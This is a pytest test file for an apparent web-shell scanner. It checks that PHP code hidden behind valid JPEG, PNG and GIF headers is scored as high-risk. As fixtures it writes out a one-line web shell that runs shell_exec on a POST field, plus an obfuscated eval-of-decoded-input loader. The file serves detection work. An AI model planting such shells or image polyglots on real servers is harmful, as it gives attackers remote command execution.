"""Tests for scoring the payload hidden behind a valid image header."""

from __future__ import annotations

import pytest

from shellsweep.hunt.scanner import LEVEL_HIGH, RuleSet, scan

JPEG = b"\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00"
PNG = b"\x89PNG\r\n\x1a\n"
GIF = b"GIF89a"

PAYLOAD = b'<?php $c = $_POST["x"]; echo shell_exec($c); ?>\n'

CASES = [
    ("uploads/logo.jpg", JPEG, 1),
    ("uploads/logo.png", PNG, 3),
    ("uploads/logo.gif", GIF, 1),
]


@pytest.mark.parametrize(("name", "header", "line"), CASES)
def test_polyglot_payload_is_scored_as_php(
    make_tree, ruleset: RuleSet, name: str, header: bytes, line: int, tmp_path
) -> None:
    target = tmp_path / name
    target.parent.mkdir(parents=True)
    target.write_bytes(header + PAYLOAD)

    finding = next(f for f in scan(tmp_path, ruleset=ruleset, min_score=1).findings)

    ids = {reason.rule_id: reason for reason in finding.reasons}
    assert "context.polyglot" in ids
    assert "php.command_exec" in ids
    assert finding.level == LEVEL_HIGH, finding.score
    # Line numbers point into the real file, not into an extracted fragment.
    assert ids["php.command_exec"].line == line
    assert "shell_exec" in ids["php.command_exec"].excerpt


def test_embedded_line_numbers_are_shifted(make_tree, ruleset: RuleSet, tmp_path) -> None:
    target = tmp_path / "media/photo.jpg"
    target.parent.mkdir(parents=True)
    target.write_bytes(
        JPEG + b"\n\n" + b"<?php\necho 'x';\neval(gzinflate(base64_decode($_GET['p'])));\n?>\n"
    )
    finding = next(f for f in scan(tmp_path, ruleset=ruleset, min_score=1).findings)
    eval_reason = next(
        reason for reason in finding.reasons if reason.rule_id == "php.obfuscation.decode_to_eval"
    )
    assert eval_reason.line == 5


def test_media_without_php_still_scores_nothing(make_tree, ruleset: RuleSet, tmp_path) -> None:
    target = tmp_path / "uploads/photo.gif"
    target.parent.mkdir(parents=True)
    target.write_bytes(GIF + b"\x00" * 64)
    assert scan(tmp_path, ruleset=ruleset, min_score=1).findings == []
